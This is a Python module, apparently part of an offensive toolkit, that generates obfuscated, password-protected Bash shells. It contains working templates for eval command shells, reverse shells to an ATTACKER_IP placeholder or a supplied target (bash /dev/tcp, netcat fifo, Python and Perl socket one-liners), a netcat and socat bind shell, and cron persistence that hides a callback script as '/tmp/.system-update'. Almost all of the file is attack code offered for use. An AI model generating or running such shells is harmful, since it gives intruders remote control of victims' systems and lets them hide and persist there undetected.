"""
Bash Shell Generator Module

Generates obfuscated Bash/sh shells for Unix/Linux systems.
Supports reverse shells, bind shells, and command execution shells.
"""

import base64
import hashlib
import random
import string

from .base_generator import BaseShellGenerator


class BashShellGenerator(BaseShellGenerator):
    """Generate obfuscated Bash shell scripts."""

    def __init__(self, password: str, obfuscation_level: int = 2):
        """Initialize Bash generator.

        Args:
            password: Password to protect the shell
            obfuscation_level: 0=none, 1=basic, 2=medium, 3=advanced
        """
        super().__init__(password, obfuscation_level)

    def get_language_name(self) -> str:
        """Return the language name."""
        return "Bash"

    def get_file_extension(self) -> str:
        """Return the file extension."""
        return ".sh"

    def _create_password_check(self) -> str:
        """Create password verification code in Bash."""
        pass_var = self.var_names["pass"]

        if self.obfuscation_level == 0:
            pass_hash = hashlib.md5(self.password.encode()).hexdigest()
            return f"""
if [ "$(echo -n "$1" | md5sum | cut -d' ' -f1)" != "{pass_hash}" ]; then
    exit 1
fi"""

        elif self.obfuscation_level >= 1:
            # Use SHA256 for higher obfuscation
            pass_hash = hashlib.sha256(self.password.encode()).hexdigest()
            hash_b64 = base64.b64encode(pass_hash.encode()).decode()

            return f"""
{pass_var}=$(echo "{hash_b64}" | base64 -d)
if [ "$(echo -n "$1" | sha256sum | cut -d' ' -f1)" != "${{{pass_var}}}" ]; then
    exit 1
fi"""

        return ""

    def generate_basic_shell(self) -> str:
        """Generate a basic Bash command execution shell."""
        pass_check = self._create_password_check()
        cmd_var = self.var_names["cmd"]

        shell = f"""#!/bin/bash
# Simple command execution shell
{pass_check}

while IFS= read -r {cmd_var}; do
    eval "${cmd_var}" 2>&1
done
"""
        return shell

    def generate_stealth_shell(self) -> str:
        """Generate a stealthier Bash shell with obfuscation."""
        pass_check = self._create_password_check()
        cmd_var = self.var_names["cmd"]
        result_var = self.var_names["result"]

        # Base64 encoded command execution
        shell = f"""#!/bin/bash
# Stealth command execution shell
{pass_check}

while IFS= read -r {cmd_var}; do
    {result_var}=$(echo "${cmd_var}" | base64 -d)
    eval "${result_var}" 2>&1
done
"""
        return shell

    def generate_advanced_shell(self) -> str:
        """Generate advanced Bash shell with reverse shell capability."""
        pass_check = self._create_password_check()

        shell = f"""#!/bin/bash
# Advanced reverse shell
{pass_check}

# Read target from second argument
TARGET=$2
PORT=$3

if [ -z "$TARGET" ] || [ -z "$PORT" ]; then
    echo "Usage: $0 <password> <target_ip> <port>"
    exit 1
fi

# Reverse shell connection
bash -i >& /dev/tcp/$TARGET/$PORT 0>&1 &

# Alternative methods
if [ $? -ne 0 ]; then
    # Try with netcat
    rm -f /tmp/f; mkfifo /tmp/f
    cat /tmp/f | /bin/sh -i 2>&1 | nc $TARGET $PORT > /tmp/f &
fi

if [ $? -ne 0 ]; then
    # Try with Python
    python -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\\'$TARGET\\',$PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\\'/bin/sh\\',\\'-i\\'])" &
fi
"""
        return shell

    def generate_eval_shell(self) -> str:
        """Generate eval-based shell for direct execution."""
        pass_check = self._create_password_check()

        shell = f"""#!/bin/bash
# Direct eval shell
{pass_check}

eval "$2"
"""
        return shell

    def generate_oneliner(self) -> str:
        """Generate a one-liner Bash shell."""
        pass_hash = hashlib.md5(self.password.encode()).hexdigest()

        return f"""#!/bin/bash
[ "$(echo -n "$1"|md5sum|cut -d' ' -f1)" = "{pass_hash}" ]&&while read c;do eval "$c" 2>&1;done
"""

    def generate_bind_shell(self, port: int = 4444) -> str:
        """Generate a bind shell that listens on a port.

        Args:
            port: Port to listen on
        """
        pass_check = self._create_password_check()

        shell = f"""#!/bin/bash
# Bind shell - listens on port {port}
{pass_check}

PORT=${{2:-{port}}}

# Try netcat-openbsd
if command -v nc &> /dev/null; then
    rm -f /tmp/f; mkfifo /tmp/f
    cat /tmp/f | /bin/bash -i 2>&1 | nc -l -p $PORT > /tmp/f
fi

# Try netcat-traditional
if [ $? -ne 0 ]; then
    nc -l -p $PORT -e /bin/bash
fi

# Try socat
if [ $? -ne 0 ] && command -v socat &> /dev/null; then
    socat TCP-LISTEN:$PORT,reuseaddr,fork EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
fi

# Try pure bash
if [ $? -ne 0 ]; then
    while true; do
        bash -i >& /dev/tcp/0.0.0.0/$PORT 0>&1
        sleep 1
    done
fi
"""
        return shell

    def generate_reverse_shell(self, target: str = "ATTACKER_IP", port: int = 4444) -> str:
        """Generate a reverse shell that connects back.

        Args:
            target: Target IP address placeholder
            port: Target port
        """
        pass_check = self._create_password_check()

        shell = f"""#!/bin/bash
# Reverse shell - connects to {target}:{port}
{pass_check}

TARGET=${{2:-{target}}}
PORT=${{3:-{port}}}

# Method 1: /dev/tcp (bash built-in)
exec 5<>/dev/tcp/$TARGET/$PORT
cat <&5 | while read line; do $line 2>&5 >&5; done

# Method 2: netcat
if [ $? -ne 0 ] && command -v nc &> /dev/null; then
    rm -f /tmp/f; mkfifo /tmp/f
    cat /tmp/f | /bin/bash -i 2>&1 | nc $TARGET $PORT > /tmp/f
fi

# Method 3: Python
if [ $? -ne 0 ] && command -v python &> /dev/null; then
    python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("'$TARGET'",'$PORT'));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
fi

# Method 4: Perl
if [ $? -ne 0 ] && command -v perl &> /dev/null; then
    perl -e 'use Socket;$i="'$TARGET'";$p='$PORT';socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){'{'}open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");{'}'};'
fi
"""
        return shell

    def generate_cron_persistence(self) -> str:
        """Generate a shell that installs itself in cron for persistence."""
        pass_check = self._create_password_check()

        shell = f"""#!/bin/bash
# Persistence via cron
{pass_check}

TARGET=$2
PORT=$3
INTERVAL=${{4:-5}}

# Create reverse shell script
SHELL_SCRIPT="/tmp/.system-update-$RANDOM"
cat > $SHELL_SCRIPT << 'EOFSHELL'
#!/bin/bash
bash -i >& /dev/tcp/$TARGET/$PORT 0>&1
EOFSHELL

chmod +x $SHELL_SCRIPT

# Add to cron
(crontab -l 2>/dev/null; echo "*/$INTERVAL * * * * $SHELL_SCRIPT") | crontab -

echo "[+] Persistence installed: Every $INTERVAL minutes"
echo "[+] Script location: $SHELL_SCRIPT"
"""
        return shell
